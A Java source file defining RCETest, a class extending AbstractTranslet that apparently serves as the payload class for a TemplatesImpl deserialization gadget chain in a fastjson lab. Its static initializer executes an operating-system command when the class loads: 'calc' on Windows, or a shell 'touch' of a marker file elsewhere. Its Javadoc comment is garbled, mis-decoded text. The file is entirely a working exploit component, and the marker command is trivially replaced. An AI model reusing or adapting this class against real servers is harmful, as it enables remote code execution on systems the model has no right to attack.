package com.nk7.v1224;

import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;

/**
 * TemplatesImpl 閾剧敤鐨勬伓鎰忕被锛堢户鎵?AbstractTranslet锛夛紝浠呬緵鏈湴闈跺満瀛︿範銆?
 */
public class RCETest extends AbstractTranslet {

    static {
        try {
            String os = System.getProperty("os.name", "").toLowerCase();
            if (os.contains("win")) {
                Runtime.getRuntime().exec("calc");
            } else {
                Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", "touch /tmp/fastjson-templates-lab"});
            }
        } catch (Throwable ignored) {
        }
    }

    public RCETest() {
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {
    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler)
            throws TransletException {
    }
}

